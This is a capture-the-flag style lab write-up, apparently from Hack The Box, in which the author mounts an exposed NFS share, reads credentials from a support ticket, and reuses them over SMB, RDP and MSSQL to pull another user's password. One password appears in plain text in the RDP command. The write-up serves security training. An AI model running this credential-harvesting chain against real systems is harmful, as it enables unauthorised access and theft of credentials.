
# Footprinting Lab - Medium | Penetration Testing Report

**Target IP**: `10.x.202.x`  
**Target Username**: `HTB`

## Objective

This assessment focused on an internal server accessible to all internal users at Inlanefreight Ltd. Our goal was to enumerate the system and ultimately extract the credentials for the user `HTB`.

---

## Service Enumeration

### Nmap Scan Results

Revealed open services:

- **NFS**
- **SMB**
- **RDP**
- **WinRM**

---

## NFS Enumeration

```bash
mkdir target-NFS
sudo mount -t nfs 10.x.202.x:/ ./target-NFS/ -o nolock
```

Attempting to access `TechSupport` folder directly was denied:

```bash
cd TechSupport
# Permission denied
```

Listing contents as root:

```bash
sudo ls -l TechSupport
```

Found:

```
-rwx------ 1 nobody nogroup 1305 Nov 10  2021 ticket4********2.txt
```

Reading the file:

```bash
sudo cat TechSupport/ticket4********2.txt
```

Discovered credentials:

```
user="alex"
password="******D"
```

---

## SMB Enumeration with Alex's Credentials

```bash
smbclient -U alex -L //10.x.202.x/
```

Listed shares:

```
Sharename       	Type
---------      			 ----
ADMIN$          		Disk
C$            			Disk
devshare        		Disk
IPC$            		IPC
Users          			Disk
```

Accessing `devshare`:

```bash
smbclient -U alex //10.x.202.x/devshare
```

Found:

```
important.txt → sa:8*****3
```

---

## RDP Access as Alex

```bash
xfreerdp /u:alex /p:'lol123!mD' /v:10.x.202.x /cert:ignore /dynamic-resolution
```

Successful login. Found MSSQL Server Management Studio installed.

Checked:

```
C:\Users\alex\devshare\important.txt
```

Confirmed same credentials:

```
sa:8*****3
```

---

## SQL Server Access

Logged into SQL Server as Administrator with:

```
Password: 8*****3
```

Executed:

```sql
SELECT password FROM dbo.devsacc WHERE name='HTB';
```

Successfully retrieved the `HTB` user credentials.

---

## Summary

| Step              | Outcome                              |
|-------------------|---------------------------------------|
| NFS Enumeration   | Discovered Alex's credentials         |
| SMB Enumeration   | Found SQL Admin password              |
| RDP Session       | Verified SQL creds + Admin session    |
| MSSQL Access      | Extracted HTB user credentials        |

---

## Lessons Learned

- Misconfigured NFS allows sensitive file exposure.
- Weak internal credentials facilitate lateral movement.
- Multi-protocol access leads to privilege escalation.

---

**Status**: ✅ `HTB` user credentials successfully retrieved.
